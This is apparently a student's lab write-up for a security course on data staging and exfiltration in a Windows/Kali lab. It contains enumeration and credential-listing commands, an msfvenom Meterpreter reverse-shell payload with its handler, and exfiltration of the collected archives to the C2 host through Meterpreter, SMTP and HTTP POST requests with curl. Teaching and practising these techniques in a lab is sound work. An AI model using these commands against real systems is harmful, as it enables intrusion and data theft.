# SEC335 Lab: Data Staging and Exfiltration

## Task 1: Enumeration (30 pts)

### Environment Setup

Confirm access to the Windows 10 VM as `champuser` and create the working directory for output files.

```powershell
mkdir C:\temp
```
<img width="667" height="478" alt="image" src="https://github.com/user-attachments/assets/d191adf4-0fed-4ca2-a025-8e41f7c16dd4" />

### Enumeration Script

Save all 12 commands to a single script (`.bat` or `.ps1`) that redirects each command's output to its own file in `C:\temp\`.

```powershell
whoami /all > C:\temp\01_user_groups_privileges.txt 2>&1

tasklist > C:\temp\02_running_processes.txt 2>&1

netstat -ano > C:\temp\03_network_connections.txt 2>&1

sc.exe query > C:\temp\04_running_services.txt 2>&1

net.exe user > C:\temp\05_local_users.txt 2>&1

net.exe localgroup > C:\temp\06_local_groups.txt 2>&1

net.exe localgroup Administrators > C:\temp\07_administrators.txt 2>&1

ipconfig /all > C:\temp\08_network_configuration.txt 2>&1

netsh advfirewall show allprofiles > C:\temp\09_firewall_policies.txt 2>&1

arp -a > C:\temp\10_arp_table.txt 2>&1

net.exe session > C:\temp\11_smb_sessions.txt 2>&1

systeminfo > C:\temp\12_system_information.txt 2>&1
```
<img width="686" height="474" alt="image" src="https://github.com/user-attachments/assets/0ce42894-52df-44a2-90a0-a22c912aeb6f" />

Run the script as `champuser` and confirm the output files were created.

```powershell
dir C:\temp
```
<img width="797" height="385" alt="image" src="https://github.com/user-attachments/assets/9d33c8ec-26ae-4afb-8280-43dad769ef14" />

### Command 1 — Current user, groups, and privileges

```powershell
whoami /all > C:\temp\01_user_groups_privileges.txt 2>&1
```
<img width="952" height="569" alt="image" src="https://github.com/user-attachments/assets/74510367-5502-47dc-ba02-3401a664cdf2" />

### Command 2 — Running processes

```powershell
tasklist > C:\temp\02_running_processes.txt 2>&1
```
<img width="695" height="626" alt="image" src="https://github.com/user-attachments/assets/08dc555b-8dcb-4c42-b12d-dcd625d78bfa" />

### Command 3 — Open network sockets and connections

```powershell
netstat -ano > C:\temp\03_network_connections.txt 2>&1
```
<img width="592" height="698" alt="image" src="https://github.com/user-attachments/assets/c182e1b8-cc12-45e8-9683-10159492924a" />

### Command 4 — Running services

```powershell
sc.exe query > C:\temp\04_running_services.txt 2>&1
```
<img width="561" height="488" alt="image" src="https://github.com/user-attachments/assets/747443e7-1657-46b2-a42a-b6b852c5254e" />

### Command 5 — All local user accounts

```powershell
net.exe user > C:\temp\05_local_users.txt 2>&1
```
<img width="583" height="209" alt="image" src="https://github.com/user-attachments/assets/18594051-512d-4202-9200-32b8f5b44f76" />

### Command 6 — All local groups

```powershell
net.exe localgroup > C:\temp\06_local_groups.txt 2>&1
```
<img width="339" height="510" alt="image" src="https://github.com/user-attachments/assets/14259512-515c-4b29-8e61-96546510e476" />
### Command 7 — Users in the Administrators group

```powershell
net.exe localgroup Administrators > C:\temp\07_administrators.txt 2>&1
```
<img width="746" height="280" alt="image" src="https://github.com/user-attachments/assets/fed8c2f7-9f84-49f7-884a-3ac58b04c977" />

### Command 8 — Network configuration (IP, gateway, DNS)

```powershell
ipconfig /all > C:\temp\08_network_configuration.txt 2>&1
```
<img width="600" height="441" alt="image" src="https://github.com/user-attachments/assets/9bedb4ca-8223-4a5d-9ba2-9128f16cc905" />

### Command 9 — Firewall policies

```powershell
netsh advfirewall show allprofiles > C:\temp\09_firewall_policies.txt 2>&1
```
<img width="675" height="507" alt="image" src="https://github.com/user-attachments/assets/f9631d85-3b03-4933-aefd-57fb43634df1" />

### Command 10 — ARP table

```powershell
arp -a > C:\temp\10_arp_table.txt 2>&1
```
<img width="518" height="527" alt="image" src="https://github.com/user-attachments/assets/11467bcc-adfc-4c20-8e5e-0b95d8ca924f" />

### Command 11 — SMB sessions

```powershell
net.exe session > C:\temp\11_smb_sessions.txt 2>&1
```
<img width="317" height="108" alt="image" src="https://github.com/user-attachments/assets/e0199502-e7e2-4259-9384-3b9127651216" />

### Command 12 — System information

```powershell
systeminfo > C:\temp\12_system_information.txt 2>&1
```
<img width="592" height="534" alt="image" src="https://github.com/user-attachments/assets/f15140d6-54ac-4274-aaba-ee36c6fba886" />

### Additional LOLBin Research (5 commands)

For each: command + flags, what it gathers, why an attacker wants it.

**1.** 
- LOLBin: `cmdkey`
- Command: `cmdkey /list > C:\temp\13_cmdkey_credentials.txt 2>&1`
- Information gathered: Stored Windows credentials, domain accounts, and saved network passwords stored in the Windows Credential Manager
- Attacker value: Identifies cached credentials and generic target servers that can be reused for privilege escalation or lateral movement without triggering password spray alerts.

**2.** 
- LOLBin: `wmic`
- Command: `wmic qfe list brief > C:\temp\14_installed_patches.txt 2>&1`
- Information gathered: Installed Quick Fix Engineering (QFE) Windows updates, hotfixes, and patch dates
- Attacker value: Reveals missing security updates and patch levels to target known privilege escalation vulnerabilities (e.g., specific kernel exploits).

**3.** 
- LOLBin: `nltest`
- Command: `nltest /dclist: > C:\temp\15_domain_controllers.txt 2>&1`
- Information gathered: List of active Domain Controllers across the Active Directory domain environment
- Attacker value: Highlights key Active Directory infrastructure targets for Kerberoasting, AS-REP roasting, or domain controller targeting.

**4.** 
- LOLBin: `driverquery`
- Command: `driverquery /v > C:\temp\16_installed_drivers.txt 2>&1`
- Information gathered: Installed device drivers, display names, driver types, and running status
- Attacker value: Identifies third-party kernel drivers vulnerable to Bring Your Own Vulnerable Driver (BYOVD) attacks or security software drivers (EDR/AV) that need to be bypassed.

**5.** 
- LOLBin: `reg`
- Command: `reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Run > C:\temp\17_user_startup.txt 2>&1`
- Information gathered: Registry keys configured to automatically run applications upon user logon
- Attacker value: Discovers current persistence mechanisms on the machine and identifies potential binary hijacking or permission weak points in existing startup tasks.


### Compression — All 4 Tools

Compress all Task 1 output files into one archive using each tool below, with a screenshot of each run.

**7-Zip (command-line)**

```powershell
& "C:\Program Files\7-Zip\7z.exe" a C:\temp\enum_stage1.7z C:\temp\*.txt
```
<img width="719" height="224" alt="image" src="https://github.com/user-attachments/assets/7e79438d-2aae-42a7-8a02-3fa93ba4b10b" />

**tar (native Windows)**

```powershell
tar -czvf C:\temp\enum_stage2.tar.gz -C C:\temp\ 01_user_groups_privileges.txt 02_running_processes.txt 03_network_connections.txt 04_running_services.txt 05_local_users.txt 06_local_groups.txt 07_administrators.txt 08_network_configuration.txt 09_firewall_policies.txt 10_arp_table.txt 11_smb_sessions.txt 12_system_information.txt
```
<img width="1040" height="233" alt="image" src="https://github.com/user-attachments/assets/61e2386e-55b9-4220-933a-aeb15ae20182" />

**PowerShell Compress-Archive**

```powershell
Compress-Archive -Path C:\temp\*.txt -DestinationPath C:\temp\enum_stage3.zip
```
<img width="730" height="37" alt="image" src="https://github.com/user-attachments/assets/baef1428-7374-4e87-9059-944b0a298aac" />

**makecab**

makecab cannot take multiple file arguments into command line in order to compress, so I made a directive file at C:\temp\cab.ddf containing files I wanted compressed with instructions

```
.OPTION EXPLICIT
.Set CabinetNameTemplate=enum_stage4.cab
.Set DiskDirectoryTemplate=C:\temp
.Set CompressionType=MSZIP
.Set MaxDiskSize=0
C:\temp\01_user_groups_privileges.txt
C:\temp\02_running_processes.txt
C:\temp\03_network_connections.txt
C:\temp\04_running_services.txt
C:\temp\05_local_users.txt
C:\temp\06_local_groups.txt
C:\temp\07_administrators.txt
C:\temp\08_network_configuration.txt
C:\temp\09_firewall_policies.txt
C:\temp\10_arp_table.txt
C:\temp\11_smb_sessions.txt
C:\temp\12_system_information.txt
```

Then I ran this command in order to compress

```powershell
makecab /F C:\temp\cab.ddf
```

<img width="528" height="158" alt="image" src="https://github.com/user-attachments/assets/49ef89ca-5543-4c31-8293-eba94f203886" />

Confirm all four archives exist in `C:\temp\`.

```powershell
dir C:\temp\*.7z, C:\temp\*.tar.gz, C:\temp\*.zip, C:\temp\*.cab
```

<img width="652" height="202" alt="image" src="https://github.com/user-attachments/assets/715624b7-1017-4b5d-b2b0-d6c27a584145" />

---

## Task 2: Exfiltration via C2 Channel (30 pts)

### Part A: Reverse Shell Setup (10 pts)

Generate a Meterpreter payload for the Windows VM on a non-default port (not 4444).

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.17.37 LPORT=8443 -f exe -o /tmp/payload.exe
```
<img width="617" height="214" alt="image" src="https://github.com/user-attachments/assets/05c9ac7c-79ca-4352-84c1-ecddbab6fc64" />

Start the listener on the Kali/C2 server.

```bash
msfconsole -x "..."
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set PAYLOAD windows/x64/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > set LHOST 10.0.17.37
msf6 exploit(multi/handler) > set LPORT 8443
msf6 exploit(multi/handler) > exploit -j
```
<img width="321" height="672" alt="image" src="https://github.com/user-attachments/assets/8ef87a02-442a-4d25-9a02-63b1364d7e7c" />

Run the payload on the Windows VM and confirm the Meterpreter session opens.

<img width="702" height="64" alt="image" src="https://github.com/user-attachments/assets/8dd25cdb-8702-43b9-a4dc-16d8772237de" />

### Part B: File Exfiltration (20 pts)

Download each archive from `C:\temp\` to the C2 server using Meterpreter's `download` command.

```
sessions -i 1
meterpreter > download C:\\temp\\archive1.7z /home/champuser/loot/
meterpreter > download C:\\temp\\archive2.tar /home/champuser/loot/
meterpreter > download C:\\temp\\archive3.zip /home/champuser/loot/
meterpreter > download C:\\temp\\archive4.cab /home/champuser/loot/
```
<img width="813" height="287" alt="image" src="https://github.com/user-attachments/assets/c6f39811-8215-42b7-945d-a7797571d977" />

> Updated screenshot with correctly download cab file after realizing I needed to do more work to get all 12 files into a compression

Verify each file transferred completely and check sizes on the Kali side.

```bash
ls -la /home/champuser/loot/
```
<img width="603" height="206" alt="image" src="https://github.com/user-attachments/assets/69165a36-c5ab-4a37-ab86-a5278376bbd4" />

---

## Task 3: Archive Decompression and Verification (20 pts)

Decompress each archive on the Kali/C2 server.

```bash
7z x /home/champuser/loot/enum_stage1.7z -o/home/champuser/loot/extracted_7z/
tar -xvf /home/champuser/loot/enum_stage2.tar -C /home/champuser/loot/extracted_tar/
unzip /home/champuser/loot/enum_stage3.zip -d /home/champuser/loot/extracted_zip/
cabextract /home/champuser/loot/enum_stage4.cab -d /home/champuser/loot/extracted_cab/
```

Open one file from each decompressed archive and verify contents match the original output.

```bash
cat /home/champuser/loot/extracted1/<file>
cat /home/champuser/loot/extracted2/<file>
cat /home/champuser/loot/extracted3/<file>
cat /home/champuser/loot/extracted4/<file>
```

> Note: This section also requires a **video** submission showing each decompression command running, the extracted files, and one file from each archive opened and readable. Link it here.

[Video Of Decompression](https://drive.google.com/file/d/1D5PB4mVgNFujQ4h2DRVEDokhT9hYnmAK/view?usp=sharing)

### Questions to Answer

**Which archive format produced the smallest file?**
The smallest was 7z, followed by cab, tar, and regular zip

<img width="305" height="72" alt="image" src="https://github.com/user-attachments/assets/b8f62afa-62aa-424b-9afe-b0e69da8f1ac" />


**Which compression tool was easiest to use?**

Definitely not makecab, I had to go back and redo that section because I hadn't realized I needed a ddf file to get more than one compressed from command line.

---

## Task 4: Non-Standard Protocol Exfiltration (20 pts)

Two non-standard exfiltration methods are demonstrated below.

### SMTP

Attackers can use STMP as a vehicle to exfiltrate data that has been previously collected, or as an initial access vector to drop malware.

Install and start SMTP server on kali:
```
# installing
sudo apt install python3-aiosmtpd -y

# This command will appear to hang and won't output anything, leave the terminal window open and running and use a different instance. Once you have sent the email and waited roughly 45 seconds, cancel the program in order to get your files. Any sooner and you run the risk of corrupting the data.
sudo python3 -m aiosmtpd -n -l 0.0.0.0:25 > /tmp/smtp_capture.txt
```


From Windows, run this one liner to send the email:
```
Send-MailMessage -From "champuser@lab.local" -To "kali@lab.local" -Subject "Exfiltrated Archives" -Body "All files attached" -Attachments "C:\temp\enum_stage1.7z","C:\temp\enum_stage2.tar.gz","C:\temp\enum_stage3.zip","C:\temp\enum_stage4.cab" -SmtpServer 10.0.17.37 -Port 25
```

Using cat to insert text into a file, run this command below for the receiver script
```
cat > /tmp/extract_smtp.py << 'EOF'
from email import message_from_string
import os
import re

SAVE_DIR = "/home/kali/Desktop/smtp_exfil/"
os.makedirs(SAVE_DIR, exist_ok=True)

# Read the captured SMTP output
with open('/tmp/smtp_capture.txt', 'r') as f:
    content = f.read()

# Extract the email content between DATA markers
match = re.search(r'b\'(.*?)\'', content, re.DOTALL)
if not match:
    # Try finding raw email content directly
    start = content.find('Content-Type:')
    email_content = content[start:]
else:
    email_content = match.group(1)

msg = message_from_string(email_content)
saved = 0
for part in msg.walk():
    if part.get_content_disposition() == 'attachment':
        filename = part.get_filename()
        data = part.get_payload(decode=True)
        filepath = os.path.join(SAVE_DIR, filename)
        with open(filepath, 'wb') as f:
            f.write(data)
        print(f"Saved: {filename} ({len(data)} bytes)")
        saved += 1

print(f"Done. Extracted {saved} attachments.")
EOF
```

Then run the script in sudo to make sure access to paths is granted
```
sudo python3 /tmp/extract_smtp.py
```

<img width="582" height="200" alt="image" src="https://github.com/user-attachments/assets/41c14dfc-b5a1-4aa4-91c9-475c51392158" />


[Video Demo](https://drive.google.com/file/d/17ne6PH2yUbpcjaHgMlpUlYRDqXTnAaq4/view?usp=sharing)

### HTTP

Using post requests, attackers can send data from a client to a server and upload large amounts of data, which could be stolen files or compressed archives, to external c2 servers

On Kali download and start uploadserver:

```
sudo apt update && sudo apt install pipx -y
pipx install uploadserver
cd ~/Desktop
uploadserver 8080
```

POST the files on windows

```
curl.exe -X POST http://10.0.17.37:8080/upload -F "files=@C:\temp\enum_stage1.7z"
curl.exe -X POST http://10.0.17.37:8080/upload -F "files=@C:\temp\enum_stage2.tar.gz"
curl.exe -X POST http://10.0.17.37:8080/upload -F "files=@C:\temp\enum_stage3.zip"
curl.exe -X POST http://10.0.17.37:8080/upload -F "files=@C:\temp\enum_stage4.cab"
```

Verify the files landed on Kali

<img width="620" height="274" alt="image" src="https://github.com/user-attachments/assets/e6e374f9-0c59-4fe5-bdf9-29dd5e346546" />


[Video Demo](https://drive.google.com/file/d/18fs3wFB6l-OYU7fgOvt8_O5G5aHB3fFx/view?usp=sharing)
---

## Reflection

**1. What did you like the most about this exercise?**
I really enjoyed the self exploration aspect of it. Allowing us to go explore lolbins, exfiltration methods that aren't seen as often as some regularly used ones, I really enjoyed that.

**2. What did you like the least about this exercise?**
Definitely task 1, while it was fun finding lolbins to use it was a bit repetitive to find and take note of them, while I feel the rest of the exercise was very hands on.